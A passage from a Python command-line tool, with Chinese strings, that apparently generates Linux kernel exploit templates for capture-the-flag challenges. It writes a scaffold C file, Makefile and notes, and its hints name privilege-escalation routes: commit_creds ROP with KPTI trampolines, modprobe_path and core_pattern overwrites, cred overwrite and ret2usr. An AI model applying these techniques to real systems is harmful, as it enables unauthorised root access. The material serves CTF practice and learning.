        "- `kernel_triage` / `kernel_rootfs_scan`：确认镜像架构、rootfs `/init`、`/flag` 路径与保护",
        "- `kernel_protect_check --config kernel.config --cmdline \"<append>\" --json`：复核保护开关（也可直接用 kernel_triage 的 protections）",
        "- `kernel_exploit_plan --vuln <type> --smep <on/off> --smap <on/off> --kpti <on/off> --kaslr <on/off> --static-umh <on/off> --json`：与内置 5 路线评分交叉核对",
        "- `kernel_elf_sections --file vmlinux --symbols commit_creds,prepare_kernel_cred,modprobe_path,core_pattern --json`：取符号偏移",
        "- `kernel_gadget_scan --file vmlinux --json`：扫描 pop rdi; ret / swapgs; ret / iretq 等 gadget",
        "- `kernel_chain_plan`：x86_64 commit_creds ROP 链布局（填入 gadget/符号地址与 user_rip）",
        "- `kernel_btf_dump --file vmlinux --grep cred --json`：核对 struct cred 布局（cred_overwrite 路线）",
        "- `kernel_qemu_launch` 生成 `run.sh`、`launch.json` 与 `kernel.gdb`，本地起 QEMU 验证",
        "",
        "## 编译",
        "",
        "```sh",
        "make",
        "```",
        "",
        "> 说明：脚手架只含可编译的用户态辅助代码与 TODO，不包含自动提权逻辑；请在本地授权靶场中补全并验证。",
        "",
    ]

    exp_c = os.path.join(out_dir, "exp.c")
    make_path = os.path.join(out_dir, "Makefile")
    notes_path = os.path.join(out_dir, "notes.md")
    try:
        with open(exp_c, "w", encoding="utf-8", newline="\n") as f:
            f.write(c_code)
        with open(make_path, "w", encoding="utf-8", newline="\n") as f:
            f.write(makefile)
        with open(notes_path, "w", encoding="utf-8", newline="\n") as f:
            f.write("\n".join(notes_lines))
    except OSError as e:
        err = {"ok": False, "error": f"写入模板失败：{e}"}
        if a.json:
            write_json(err)
        else:
            print(f"[-] {err['error']}")
        return 2

    def disp(p):
        try:
            rel = os.path.relpath(p, os.getcwd()).replace("\\", "/")
            return rel if not rel.startswith("..") else p
        except ValueError:
            return p

    summary = (
        f"内核利用模板：路线 {route}（{meta['title']}）→ {disp(exp_c)} + Makefile + notes.md"
        f"；自动推荐 {recommended}，评分 {selected_row['score']}，状态 {selected_row['feasible']}"
    )
    hints = [
        "先 `make` 检查模板可编译，再把 TODO 替换为题目漏洞原语与真实内核地址",
        "SMEP/SMAP 开启时不要走 ret2usr；可用 kernel_exploit_plan 对比路线",
        f"路线选择理由：{route_reason}",
    ]
    if route == "cred_overwrite":
        hints.append("cred_overwrite 需按题目实际内核核对 struct cred 布局：先 kernel_btf_dump 查偏移，再用任意写/越界写改 uid/gid/caps")
    elif route == "commit_creds":
        hints.append("commit_creds：KPTI 开走 trampoline（+偏移按版本确认），KPTI 关走 swapgs_ret + iretq；用 kernel_gadget_scan / kernel_chain_plan 核对")
    elif route == "core_pattern":
        hints.append("core_pattern：STATIC_USERMODEHELPER 开启时优先本条；记得 core ulimit 与管道命令 256 字节限制")
    elif route == "modprobe_path":
        hints.append("modprobe_path：只需任意写 + STATIC_USERMODEHELPER 未开；触发文件用 4 字节 0xff")
    elif route == "ret2usr":
        hints.append("ret2usr：仅当 SMEP 与 SMAP 都关闭；KPTI 开时返回用户态仍需 trampoline")
    if warnings:
        hints.extend(warnings)

    out = {
        "ok": True,
        "route": route,
        "title": meta["title"],
        "auto_route": auto_route,
        "recommended": recommended,
        "route_reason": route_reason,
        "candidates": candidates,
        "arch": a.arch,
        "arch_normalized": arch_n,
        "vuln": vuln,
        "protections": {"kaslr": a.kaslr, "smep": a.smep, "smap": a.smap, "kpti": a.kpti},
        "static_usermodehelper": a.static_umh,
        "required_symbols": meta["required_symbols"],
        "exp_path": disp(exp_c),
        "makefile_path": disp(make_path),
        "notes_path": disp(notes_path),
        "files": {"exp_c": disp(exp_c), "makefile": disp(make_path), "notes": disp(notes_path)},
        "steps": meta["steps"],
        "summary": summary,
        "warnings": warnings,
        "hints": hints,
    }
    if a.json:
        write_json(out)
    else:
        print("KernelExpTemplate")
        print(f"[+] {summary}")
        print(f"[+] 路线理由：{route_reason}")
        for row in candidates:
            mark = {"yes": "可行", "unknown": "待确认", "no": "不可行"}.get(row["feasible"], row["feasible"])
            rec = " *推荐*" if row["route"] == recommended else ""
            print(f"    - {row['route']}: {mark} score={row['score']}{rec}")
        for i, s in enumerate(meta["steps"], 1):
            print(f"    {i}. {s}")
        print(f"[+] 文件：{exp_c}")
        print(f"[+] 文件：{make_path}")
        print(f"[+] 文件：{notes_path}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        if "--json" in sys.argv:
            write_json({"ok": False, "error": str(e)})
        else:
            print(f"[-] 错误: {e}", file=sys.stderr)
        sys.exit(2)
